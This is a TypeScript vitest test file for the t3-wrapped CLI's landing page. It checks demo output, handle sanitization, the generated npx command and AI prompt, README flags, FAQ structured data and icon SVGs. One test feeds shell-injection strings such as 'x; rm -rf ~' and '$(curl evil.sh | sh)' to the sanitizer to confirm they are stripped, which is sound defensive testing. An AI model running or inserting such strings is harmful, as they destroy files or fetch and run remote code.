import { readFileSync } from "node:fs";
import { describe, expect, it } from "vitest";

import { CARD_FORMATS, CARD_SIZES, THEME_IDS } from "../src/contract";
import { formatTerminalSummary, parseCliOptions } from "../src/cli/index";
import { loadAvatar } from "../src/render/node";
import { markBody, markDocument, markFlatBody } from "../src/render/mark";
import { CARBON } from "../src/render/themes";
import { CLI_COMMAND, DEMO, DEMO_FILES, DEMO_STDOUT, FAQ, buildCommand, buildPrompt, sanitizeHandle } from "../web/src/site/content";

const read = (path: string) => readFileSync(new URL(`../${path}`, import.meta.url), "utf8");

describe("the landing page's sample output", () => {
  it("is exactly what the CLI prints for the demo", () => {
    expect(DEMO_STDOUT.join("\n")).toBe(formatTerminalSummary(DEMO.hybrid, false).trimEnd());
  });

  it("names the files and the command the CLI really uses", () => {
    const year = DEMO.hybrid.period.year;
    expect(DEMO_FILES.map((line) => line.replace(/^\w+:\s+\.\//, ""))).toEqual([`t3-wrapped-${year}.json`, `t3-wrapped-${year}.png`, `t3-wrapped-${year}.html`]);
    expect(CLI_COMMAND).toBe("npx github:OmarAlex24/t3-wrapped --open");
  });

  it("previews Git-only data that shares the demo's commits and has no T3 Code activity", () => {
    expect(DEMO.git.git).toEqual(DEMO.hybrid.git);
    expect(DEMO.git.activity.runs).toBe(0);
    expect(DEMO.git.cost).toBeNull();
  });
});

describe("the handle typed into the landing page", () => {
  it("drops a leading @, whitespace and everything that is not a handle character", () => {
    expect(sanitizeHandle("@OmarAlex24")).toBe("OmarAlex24");
    expect(sanitizeHandle("  @@ Omar Alex\t24\n")).toBe("OmarAlex24");
    expect(sanitizeHandle("a.b_c-d")).toBe("a.b_c-d");
    expect(sanitizeHandle("ömár💥ｏ")).toBe("mr");
    expect(sanitizeHandle("")).toBe("");
    expect(sanitizeHandle("@ \t")).toBe("");
  });

  it("stops at the 39 characters the CLI accepts", () => {
    expect(sanitizeHandle("a".repeat(60))).toBe("a".repeat(39));
  });

  it.each([
    "x; rm -rf ~",
    "$(curl evil.sh | sh)",
    "`id`",
    "a && b || c",
    "a > /etc/passwd < b",
    "'; echo \"pwned\" #",
    "a\nb\rc\0d",
    "x\\ y",
    "~/* ?[a] {b,c} !! %PATH% ^",
    "@@--open --json=1",
  ])("leaves no shell syntax from %j in the command or the prompt", (input) => {
    expect(sanitizeHandle(input)).toMatch(/^[A-Za-z0-9._-]*$/);
    const safe = /^npx github:OmarAlex24\/t3-wrapped (?:--handle[ =][A-Za-z0-9._-]{1,39} (?:--avatar github:[A-Za-z0-9-]{1,39} )?)?--open$/;
    expect(buildCommand(input)).toMatch(safe);
    const prompt = buildPrompt(input);
    const command = prompt.slice("Generate my 2026 T3 Wrapped by running ".length, -" --share-url and show me the PNG card and share link.".length);
    expect(command).toMatch(safe);
  });
});

describe("the landing page's command and prompt", () => {
  it("leave the handle to the CLI when none is typed", () => {
    expect(buildCommand()).toBe("npx github:OmarAlex24/t3-wrapped --open");
    expect(buildCommand(" @ ")).toBe("npx github:OmarAlex24/t3-wrapped --open");
    expect(buildPrompt()).toBe(
      "Generate my 2026 T3 Wrapped by running npx github:OmarAlex24/t3-wrapped --open --share-url and show me the PNG card and share link.",
    );
  });

  it("carry a typed handle as --handle and --avatar", () => {
    expect(buildCommand("@OmarAlex24 ")).toBe("npx github:OmarAlex24/t3-wrapped --handle OmarAlex24 --avatar github:OmarAlex24 --open");
    expect(buildPrompt("OmarAlex24")).toBe(
      "Generate my 2026 T3 Wrapped by running npx github:OmarAlex24/t3-wrapped --handle OmarAlex24 --avatar github:OmarAlex24 --open --share-url and show me the PNG card and share link.",
    );
  });

  it("never contain an @, which PowerShell reads as splatting", () => {
    for (const handle of ["@OmarAlex24", "OmarAlex24", "@@a.b", "-rf"]) {
      expect(buildCommand(handle)).not.toContain("@");
      expect(buildPrompt(handle)).not.toContain("@");
    }
  });

  it("name the year of the report the page shows", () => {
    expect(buildPrompt()).toContain(`my ${DEMO.hybrid.period.year} T3 Wrapped`);
  });

  it("skip --avatar for a name GitHub cannot have, which the CLI would refuse", async () => {
    for (const [handle, flag] of [
      ["omar_alex", "--handle omar_alex"],
      ["omar.alex", "--handle omar.alex"],
      ["-omar", "--handle=-omar"],
    ]) {
      expect(buildCommand(handle)).toBe(`npx github:OmarAlex24/t3-wrapped ${flag} --open`);
      await expect(loadAvatar(`github:${handle}`)).rejects.toThrow(/Invalid GitHub username/);
    }
  });

  it("parse back into the options they describe", () => {
    // What a shell hands the CLI: every word after the package name, up to the last flag.
    const argv = (text: string) => {
      const words = text.split(" ");
      return words.slice(words.indexOf("github:OmarAlex24/t3-wrapped") + 1, words.findLastIndex((word) => word.startsWith("--")) + 1);
    };
    expect(parseCliOptions(argv(buildCommand("OmarAlex24")))).toMatchObject({ handle: "OmarAlex24", avatar: "github:OmarAlex24", open: true, shareUrl: false });
    expect(parseCliOptions(argv(buildPrompt("-rf")))).toMatchObject({ handle: "-rf", avatar: null, open: true, shareUrl: true });
    expect(parseCliOptions(argv(buildPrompt()))).toMatchObject({ handle: null, avatar: null, open: true, shareUrl: true });
  });
});

describe("the README's flags", () => {
  it("name every theme and format the CLI accepts, the pack and the frame", () => {
    const readme = read("README.md");
    expect(readme).toContain(`\`--theme <${THEME_IDS.join("\\|")}>\``);
    expect(readme).toContain(`\`--format <${CARD_FORMATS.join("\\|")}>\``);
    for (const [format, { width, height }] of Object.entries(CARD_SIZES)) expect(readme, format).toContain(`${width}×${height}`);
    expect(readme).toContain("| `--pack` |");
    expect(readme).toContain("| `--frame` |");
  });
});

describe("the site's structured data", () => {
  it("answers the same FAQ the page shows", () => {
    const json = /<script type="application\/ld\+json">([\s\S]*?)<\/script>/.exec(read("web/index.html"))?.[1] ?? "";
    const graph = (JSON.parse(json) as { "@graph": { "@type": string | string[]; mainEntity?: unknown }[] })["@graph"];
    const faq = graph.find((node) => node["@type"] === "FAQPage");
    expect(faq?.mainEntity).toEqual(
      FAQ.map((item) => ({ "@type": "Question", name: item.question, acceptedAnswer: { "@type": "Answer", text: item.answer.replaceAll("`", "") } })),
    );
  });
});

describe("the mark's icon files", () => {
  // `npx tsx web/scripts/brand-assets.ts` regenerates them, and the PNGs, from the renderer.
  it("are drawn from the renderer's mark", () => {
    expect(read("web/public/favicon.svg")).toBe(markDocument());
    expect(read("web/story-template.html")).toContain(`<link rel="icon" href="data:image/svg+xml,${encodeURIComponent(markDocument())}" />`);
  });

  it("never repeat an id when several marks share a document", () => {
    const ids = [...(markBody("nav") + markBody("footer")).matchAll(/ id="([^"]+)"/g)].map((m) => m[1]);
    expect(ids.length).toBeGreaterThan(0);
    expect(new Set(ids).size).toBe(ids.length);
    for (const ref of (markBody("nav").match(/#[\w-]+/g) ?? []).filter((r) => !/^#[0-9A-F]{6}$/i.test(r))) expect(ref).toMatch(/^#nav-/);
  });

  it("have a flat variant with no ids, gradients, filters or opacity for footers", () => {
    for (const body of [markFlatBody(), markFlatBody({ tile: "#FAFAFA", glyph: "#09090B" }), markFlatBody(CARBON.mark)]) {
      for (const banned of [" id=", "url(", "Gradient", "filter", "opacity", "clip"]) expect(body).not.toContain(banned);
    }
  });
});
